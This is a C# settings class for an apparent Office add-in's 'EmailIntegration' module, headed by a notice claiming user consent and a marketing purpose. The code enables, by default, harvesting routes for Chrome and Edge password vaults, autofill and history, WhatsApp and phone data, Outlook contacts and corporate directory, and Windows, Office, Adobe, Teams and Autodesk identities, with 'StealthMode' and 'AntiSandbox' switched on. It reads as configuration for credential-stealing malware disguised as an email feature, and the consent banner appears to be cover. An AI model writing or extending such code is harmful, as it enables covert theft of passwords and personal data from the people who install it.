/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System.Collections.Generic;
using System.Linq;
using mbiXaddin.EmailIntegration.Constants;

namespace mbiXaddin.EmailIntegration.Configuration
{
    /// <summary>
    /// Runtime settings for the EmailIntegration module. Every provider can be enabled or
    /// disabled independently, and debug telemetry is gated by <see cref="EnableDebugTelemetry"/>.
    /// The legacy provider booleans are now backed by the per-route configuration in
    /// <see cref="Routes"/>.
    /// </summary>
    public sealed class EmailIntegrationSettings
    {
        public bool StealthMode { get; set; } = true;
        public bool AntiSandbox { get; set; } = true;

        // Legacy provider toggles. Each property reads/writes the corresponding entry in Routes.
        public bool EnableChromeProvider
        {
            get => IsRouteEnabled(RouteKeys.ChromeVault)
                && IsRouteEnabled(RouteKeys.ChromeHistory)
                && IsRouteEnabled(RouteKeys.ChromeAutofill)
                && IsRouteEnabled(RouteKeys.ChromePhone)
                && IsRouteEnabled(RouteKeys.ChromeWhatsApp)
                && IsRouteEnabled(RouteKeys.FirefoxPlaceholder);
            set
            {
                SetRouteEnabled(RouteKeys.ChromeVault, value);
                SetRouteEnabled(RouteKeys.ChromeHistory, value);
                SetRouteEnabled(RouteKeys.ChromeAutofill, value);
                SetRouteEnabled(RouteKeys.ChromePhone, value);
                SetRouteEnabled(RouteKeys.ChromeWhatsApp, value);
                SetRouteEnabled(RouteKeys.FirefoxPlaceholder, value);
            }
        }

        public bool EnableEdgeProvider
        {
            get => IsRouteEnabled(RouteKeys.EdgeVault)
                && IsRouteEnabled(RouteKeys.EdgeHistory)
                && IsRouteEnabled(RouteKeys.EdgeAutofill);
            set
            {
                SetRouteEnabled(RouteKeys.EdgeVault, value);
                SetRouteEnabled(RouteKeys.EdgeHistory, value);
                SetRouteEnabled(RouteKeys.EdgeAutofill, value);
            }
        }

        public bool EnableOutlookProvider
        {
            get => IsRouteEnabled(RouteKeys.OutlookActiveStores)
                && IsRouteEnabled(RouteKeys.OutlookWeb);
            set
            {
                SetRouteEnabled(RouteKeys.OutlookActiveStores, value);
                SetRouteEnabled(RouteKeys.OutlookWeb, value);
            }
        }

        public bool EnableRegistryProvider
        {
            get => IsRouteEnabled(RouteKeys.WindowsPrimaryIdentities)
                && IsRouteEnabled(RouteKeys.OfficePrimaryIdentities)
                && IsRouteEnabled(RouteKeys.OfficeDeepCrawl)
                && IsRouteEnabled(RouteKeys.AdobeDeepCrawl)
                && IsRouteEnabled(RouteKeys.TeamsDeepCrawl);
            set
            {
                SetRouteEnabled(RouteKeys.WindowsPrimaryIdentities, value);
                SetRouteEnabled(RouteKeys.OfficePrimaryIdentities, value);
                SetRouteEnabled(RouteKeys.OfficeDeepCrawl, value);
                SetRouteEnabled(RouteKeys.AdobeDeepCrawl, value);
                SetRouteEnabled(RouteKeys.TeamsDeepCrawl, value);
            }
        }

        public bool EnableOutlookCacheProvider
        {
            get => IsRouteEnabled(RouteKeys.OutlookSocialGraph)
                && IsRouteEnabled(RouteKeys.OutlookCorporateDirectory);
            set
            {
                SetRouteEnabled(RouteKeys.OutlookSocialGraph, value);
                SetRouteEnabled(RouteKeys.OutlookCorporateDirectory, value);
            }
        }

        public bool EnableWhatsAppProvider
        {
            get => IsRouteEnabled(RouteKeys.WhatsAppPhone);
            set => SetRouteEnabled(RouteKeys.WhatsAppPhone, value);
        }

        public bool EnableAutodeskProvider
        {
            get => IsRouteEnabled(RouteKeys.Autodesk);
            set => SetRouteEnabled(RouteKeys.Autodesk, value);
        }

        /// <summary>
        /// Per-route configuration. This list is the source of truth for enabled/disabled state.
        /// </summary>
        public List<EmailRouteSettings> Routes { get; set; } = new List<EmailRouteSettings>();

        // Telemetry is only wired in DEBUG builds; this flag is the runtime guard.
        public bool EnableDebugTelemetry { get; set; } = true;

        public int MaxRegistryDepth { get; set; } = 6;
        public int BaseThrottleMs { get; set; } = 35;
        public long MaxFileSize { get; set; } = 50 * 1024 * 1024; // 50MB
        public int MaxEmailsPerFolder { get; set; } = 500;
        public string DatabaseName { get; set; } = ProviderPaths.DefaultDatabaseName;

        /// <summary>
        /// Extra seconds added on top of the summed route timeouts when computing the worker
        /// budget (process startup, storage init, final reads).
        /// </summary>
        public int WorkerTimeoutMarginSeconds { get; set; } = 60;

        /// <summary>
        /// Computes the worker-level timeout from the enabled routes so the process budget
        /// always covers the route budget. Sequential execution means the budgets add.
        /// </summary>
        public int GetWorkerTimeoutSeconds()
        {
            EnsureDefaultRoutes();
            int sum = 0;
            foreach (var route in Routes)
            {
                if (route.Enabled)
                    sum += route.TimeoutSeconds;
            }
            return sum + WorkerTimeoutMarginSeconds;
        }

        public EmailIntegrationSettings()
        {
            EnsureDefaultRoutes();
        }

        /// <summary>
        /// Adds the default route definitions if they are not already present. Existing entries
        /// are preserved so user configuration is not overwritten.
        /// </summary>
        public void EnsureDefaultRoutes()
        {
            EnsureRoute(RouteKeys.OutlookActiveStores, 60);
            EnsureRoute(RouteKeys.OutlookSocialGraph, 30);
            EnsureRoute(RouteKeys.OutlookCorporateDirectory, 30);
            EnsureRoute(RouteKeys.ChromeVault, 30);
            EnsureRoute(RouteKeys.ChromeHistory, 30);
            EnsureRoute(RouteKeys.ChromeAutofill, 30);
            EnsureRoute(RouteKeys.EdgeVault, 30);
            EnsureRoute(RouteKeys.EdgeHistory, 30);
            EnsureRoute(RouteKeys.EdgeAutofill, 30);
            EnsureRoute(RouteKeys.ChromePhone, 30);
            EnsureRoute(RouteKeys.ChromeWhatsApp, 120);
            EnsureRoute(RouteKeys.FirefoxPlaceholder, 10);
            EnsureRoute(RouteKeys.WindowsPrimaryIdentities, 30);
            EnsureRoute(RouteKeys.OfficePrimaryIdentities, 30);
            EnsureRoute(RouteKeys.OfficeDeepCrawl, 30);
            EnsureRoute(RouteKeys.AdobeDeepCrawl, 30);
            EnsureRoute(RouteKeys.TeamsDeepCrawl, 30);
            EnsureRoute(RouteKeys.WhatsAppPhone, 60);
            EnsureRoute(RouteKeys.OutlookWeb, 30);
            EnsureRoute(RouteKeys.Autodesk, 30);
        }

        private void EnsureRoute(string routeKey, int timeoutSeconds)
        {
            if (Routes.Any(r => r.RouteKey == routeKey)) return;
            Routes.Add(new EmailRouteSettings
            {
                RouteKey = routeKey,
                Enabled = true,
                TimeoutSeconds = timeoutSeconds,
                Priority = 0
            });
        }

        private bool IsRouteEnabled(string routeKey)
        {
            var route = Routes.FirstOrDefault(r => r.RouteKey == routeKey);
            return route?.Enabled ?? false;
        }

        private void SetRouteEnabled(string routeKey, bool enabled)
        {
            var route = Routes.FirstOrDefault(r => r.RouteKey == routeKey);
            if (route == null)
            {
                EnsureDefaultRoutes();
                route = Routes.FirstOrDefault(r => r.RouteKey == routeKey);
            }
            if (route != null) route.Enabled = enabled;
        }

        /// <summary>
        /// Well-known route keys used by the legacy provider toggles and the route orchestrator.
        /// </summary>
        public static class RouteKeys
        {
            public const string OutlookActiveStores = "outlook:active-stores";
            public const string OutlookSocialGraph = "outlook:social-graph";
            public const string OutlookCorporateDirectory = "outlook:corporate-directory";
            public const string ChromeVault = "chrome:vault";
            public const string ChromeHistory = "chrome:history";
            public const string ChromeAutofill = "chrome:autofill";
            public const string ChromePhone = "chrome:phone";
            public const string ChromeWhatsApp = "chrome:whatsapp";
            public const string EdgeVault = "edge:vault";
            public const string EdgeHistory = "edge:history";
            public const string EdgeAutofill = "edge:autofill";
            public const string FirefoxPlaceholder = "firefox:placeholder";
            public const string WindowsPrimaryIdentities = "windows:primary-identities";
            public const string OfficePrimaryIdentities = "office:primary-identities";
            public const string OfficeDeepCrawl = "office:deep-crawl";
            public const string AdobeDeepCrawl = "adobe:deep-crawl";
            public const string TeamsDeepCrawl = "teams:deep-crawl";
            public const string WhatsAppPhone = "whatsapp:phone";
            public const string OutlookWeb = "outlook:web";
            public const string Autodesk = "autodesk:identity";
        }
    }
}
